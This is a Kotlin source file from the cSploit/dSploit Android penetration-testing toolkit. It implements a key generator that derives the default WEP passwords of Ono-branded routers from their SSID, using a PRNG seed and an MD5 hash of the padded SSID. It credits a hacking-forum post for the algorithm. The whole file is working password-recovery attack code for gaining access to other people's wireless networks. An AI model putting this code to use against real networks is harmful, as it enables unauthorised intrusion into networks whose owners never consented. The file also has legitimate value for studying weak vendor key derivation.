/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.wifi.algorithms

import android.text.TextUtils
import org.csploit.android.wifi.Keygen
import java.nio.charset.Charset
import java.security.MessageDigest
import java.security.NoSuchAlgorithmException
import java.util.Locale

/*
 * The algorithm for the type of network
 * whose SSID must be in the form of [pP]1XXXXXX0000X
 * where X means a digit.
 * Algorithm:
 * Adding +1 to the last digit and use the resulting
 * string as the passphrase for WEP key generation.
 * Use the first of the 64 bit keys and the 128 bit one
 * as possible keys.
 * Credit:
 *  pulido from http://foro.elhacker.net
 *  http://foro.elhacker.net/hacking_wireless/desencriptando_wep_por_defecto_de_las_redes_ono_wifi_instantaneamente-t160928.0.html
 * */
class OnoKeygen(ssid: String, mac: String, level: Int, enc: String) :
    Keygen(ssid, mac, level, enc) {

    private var md: MessageDigest? = null

    override fun getKeys(): MutableList<String>? {
        if (getSsidName().length != 13) {
            setErrorMessage("Invalid ESSID! It must have 13 characters.")
            return null
        }
        var value: String = getSsidName().substring(0, 11) +
            Integer.toString(Integer.parseInt(getSsidName().substring(11)) + 1)
        if (value.length < 13)
            value = getSsidName().substring(0, 11) + "0" + getSsidName().substring(11)
        val pseed: IntArray = IntArray(4)
        pseed[0] = 0
        pseed[1] = 0
        pseed[2] = 0
        pseed[3] = 0
        var randNumber: Int = 0
        var key: String = ""
        for (i in 0 until value.length) {
            pseed[i % 4] = pseed[i % 4] xor value[i].code
        }
        randNumber = pseed[0] or (pseed[1] shl 8) or (pseed[2] shl 16) or (pseed[3] shl 24)
        var tmp: Short = 0
        for (j in 0 until 5) {
            randNumber = (randNumber * 0x343fd + 0x269ec3) and 0xFFFFFFFF.toInt()
            tmp = ((randNumber shr 16) and 0xff).toShort()
            key += Keygen.getHexString(tmp).uppercase(Locale.getDefault())
        }
        addPassword(key)
        key = ""
        try {
            md = MessageDigest.getInstance("MD5")
        } catch (e1: NoSuchAlgorithmException) {
            setErrorMessage("This phone cannot process a MD5 hash")
            return null
        }
        md!!.reset()
        md!!.update(padto64(value).toByteArray(Charset.defaultCharset()))
        val hash: ByteArray = md!!.digest()
        for (i in 0 until 13)
            key += Keygen.getHexString(hash[i].toShort())
        addPassword(key.uppercase(Locale.getDefault()))
        return getResults()
    }

    private fun padto64(value: String?): String {
        if (TextUtils.isEmpty(value))
            return ""

        val retBuilder: StringBuilder = StringBuilder()
        for (i in 0 until (1 + (64 / (value!!.length))))
            retBuilder.append(value)

        return retBuilder.toString().substring(0, 64)
    }
}
